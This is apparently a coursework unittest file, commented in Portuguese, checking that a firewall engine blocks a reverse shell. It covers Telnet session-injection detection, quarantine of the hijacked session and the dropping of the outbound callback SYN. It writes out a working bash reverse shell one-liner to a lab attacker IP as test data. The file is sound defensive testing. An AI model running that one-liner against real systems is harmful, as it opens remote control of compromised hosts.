"""Defesa contra reverse shell (TP2, task 4), com tráfego só em memória.

A reverse shell tem duas etapas e a firewall tem uma defesa para cada uma:

  Etapa 1 — injeção na sessão Telnet (cliente -> servidor) de um comando que
  manda o servidor abrir uma shell de volta ao atacante.
    - Perfil `defendida`: o Telnet está fechado por política, portanto a injeção
      nem sequer chega a acontecer (prevenção, rótulo telnet_password_sniffing).
    - Perfil `ensaio_telnet`: o Telnet é permitido para o ensaio; aí o detetor
      tcp_session_hijacking apanha a colisão (mesmo seq, conteúdo diferente).

  Etapa 2 — a ligação de saída servidor -> atacante:9090. Não existe serviço que
  autorize o sentido servidores -> clientes, logo o SYN é descartado por omissão.
  Esta contenção é independente do perfil e é a defesa decisiva: mesmo que o
  servidor fosse comprometido, não consegue abrir a ligação de retorno.
"""

import json
import sys
import unittest
from pathlib import Path
from unittest.mock import patch

from scapy.layers.inet import IP, TCP
from scapy.packet import Raw

FIREWALL = Path(__file__).resolve().parents[1] / "firewall"
sys.path.insert(0, str(FIREWALL))

from detetores import carregar
from detetores.base import Contexto
from motor import Motor
from politica import selecionar_perfil

CLIENTE = "10.44.10.10"
SERVIDOR = "10.44.30.10"
ATACANTE = "10.44.10.20"
PORTA_RS = 9090
UTC = "2026-11-26T10:00:00.000+00:00"
ENSAIO = "T20-reverse_shell-defended-1"
# O mesmo comando que ataques/reverse_shell.py injeta na sessão.
COMANDO = b"\n/bin/bash -i >& /dev/tcp/10.44.10.20/9090 0>&1\n"


class TestReverseShell(unittest.TestCase):
    def setUp(self):
        self.config = json.loads((FIREWALL / "politica.json").read_text(encoding="utf-8"))

    def motor(self, perfil):
        politica = selecionar_perfil(self.config, perfil)
        with patch("motor.time.monotonic", return_value=0):
            return Motor(politica, carregar(politica))

    def contexto(self, carga, instante=0, *, retorno=False, origem=None, destino=None):
        interfaces = ("eth1", "eth0") if retorno else ("eth0", "eth1")
        caminho = ("servidores", "clientes") if retorno else ("clientes", "servidores")
        src, dst = (SERVIDOR, CLIENTE) if retorno else (CLIENTE, SERVIDOR)
        pacote = IP(src=origem or src, dst=destino or dst) / carga
        return Contexto(IP(bytes(pacote)), UTC, instante, *interfaces, *caminho, ENSAIO)

    def decidir(self, motor, carga, instante=0, **opcoes):
        resultado = motor.decidir(self.contexto(carga, instante, **opcoes))
        if resultado.decisao.acao == "allow":
            motor.confirmar(resultado)
        return resultado

    def abrir_tcp(self, motor, porta):
        passos = [
            (TCP(sport=50000, dport=porta, flags="S", seq=10), False),
            (TCP(sport=porta, dport=50000, flags="SA", seq=20, ack=11), True),
            (TCP(sport=50000, dport=porta, flags="A", seq=11, ack=21), False),
        ]
        for i, (segmento, retorno) in enumerate(passos):
            self.assertEqual(
                self.decidir(motor, segmento, 0.1 + i / 10, retorno=retorno).decisao.acao,
                "allow",
            )

    def test_ligacao_de_retorno_e_sempre_descartada(self):
        """Etapa 2: o SYN de saída servidor->atacante não tem serviço que o autorize."""
        for perfil in ("defendida", "ensaio_telnet"):
            with self.subTest(perfil=perfil):
                motor = self.motor(perfil)
                syn = TCP(sport=40000, dport=PORTA_RS, flags="S", seq=100)
                decisao = self.decidir(motor, syn, retorno=True, destino=ATACANTE).decisao
                self.assertEqual(decisao.acao, "drop")
                self.assertEqual(decisao.detetor, "politica")

    def test_injecao_em_telnet_fechado_e_prevenida_pela_politica(self):
        """Etapa 1 em `defendida`: sem Telnet não há sessão para sequestrar."""
        motor = self.motor("defendida")
        injetado = TCP(sport=50000, dport=23, flags="A", seq=11, ack=21) / Raw(load=COMANDO)
        decisao = self.decidir(motor, injetado).decisao
        self.assertEqual(decisao.acao, "drop")
        self.assertEqual(decisao.detetor, "politica")
        self.assertEqual(decisao.ataque, "telnet_password_sniffing")

    def test_injecao_em_telnet_aberto_dispara_hijacking(self):
        """Etapa 1 em `ensaio_telnet`: a colisão de seq revela a injeção."""
        motor = self.motor("ensaio_telnet")
        self.abrir_tcp(motor, 23)
        legitimo = TCP(sport=50000, dport=23, flags="PA", seq=11, ack=21) / Raw(load=b"ls\r\n")
        self.assertEqual(self.decidir(motor, legitimo, 0.5).decisao.acao, "allow")
        injetado = TCP(sport=50000, dport=23, flags="A", seq=11, ack=21) / Raw(load=COMANDO)
        decisao = self.decidir(motor, injetado, 0.6).decisao
        self.assertEqual(decisao.acao, "drop")
        self.assertEqual(decisao.detetor, "tcp_session_hijacking")
        self.assertEqual(decisao.ataque, "tcp_session_hijacking")

    def test_sessao_comprometida_fica_em_quarentena(self):
        """Depois de detetada, toda a ligação sequestrada é descartada (quarentena)."""
        motor = self.motor("ensaio_telnet")
        self.abrir_tcp(motor, 23)
        self.decidir(motor, TCP(sport=50000, dport=23, flags="PA", seq=11, ack=21) / Raw(load=b"ls\r\n"), 0.5)
        self.decidir(motor, TCP(sport=50000, dport=23, flags="A", seq=11, ack=21) / Raw(load=COMANDO), 0.6)
        # Tráfego seguinte da mesma ligação, mesmo o de retorno do servidor, cai.
        resposta = TCP(sport=23, dport=50000, flags="PA", seq=21, ack=60) / Raw(load=b"saida\r\n")
        decisao = self.decidir(motor, resposta, 0.7, retorno=True).decisao
        self.assertEqual(decisao.acao, "drop")
        self.assertEqual(decisao.detetor, "tcp_session_hijacking")


if __name__ == "__main__":
    unittest.main()
